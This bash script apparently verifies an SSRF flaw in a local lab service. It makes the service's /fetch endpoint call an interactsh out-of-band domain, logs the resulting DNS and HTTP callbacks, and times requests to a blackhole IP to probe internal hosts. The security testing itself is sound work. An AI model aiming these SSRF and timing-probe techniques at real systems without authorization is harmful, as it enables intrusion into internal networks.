#!/bin/bash
# Capture BOTH OOB channels (DNS + HTTP) and the timing differential, so the
# training records carry measured numbers instead of invented ones.
cd /tmp || exit 1
rm -f oob2.json oob2.log
interactsh-client -json -o /tmp/oob2.json -n 2 >/tmp/oob2.log 2>&1 &
PID=$!
U=""
for _ in $(seq 1 20); do
  U=$(grep -oE "[a-z0-9]{10,}\.oast\.(pro|fun|site|online|me|live)" /tmp/oob2.log | head -1)
  [ -n "$U" ] && break
  sleep 1
done
echo "URL=$U"
curl -s -o /dev/null -w "ssrf_body_code=%{http_code} size=%{size_download}\n" \
  "http://127.0.0.1:8080/fetch?url=http://$U/proof?marker=r20"
for _ in $(seq 1 25); do
  [ "$(wc -l < /tmp/oob2.json 2>/dev/null || echo 0)" -ge 2 ] && break
  sleep 1
done
echo "events=$(wc -l < /tmp/oob2.json 2>/dev/null || echo 0)"
python3 - <<'PY'
import json
try:
    rows=[json.loads(l) for l in open('/tmp/oob2.json') if l.strip()]
except Exception as e:
    print('parse', e); rows=[]
for r in rows:
    print({k:r.get(k) for k in ('protocol','unique-id','q-type','remote-address','method','path')})
PY
kill "$PID" 2>/dev/null
echo "--- timing"
curl -s -o /dev/null -w "fast=%{time_total}\n" "http://127.0.0.1:8080/fetch?url=http://127.0.0.1:8080/health"
curl -s -o /dev/null -w "blackhole=%{time_total}\n" "http://127.0.0.1:8080/fetch?url=http://10.255.255.1:81/x"
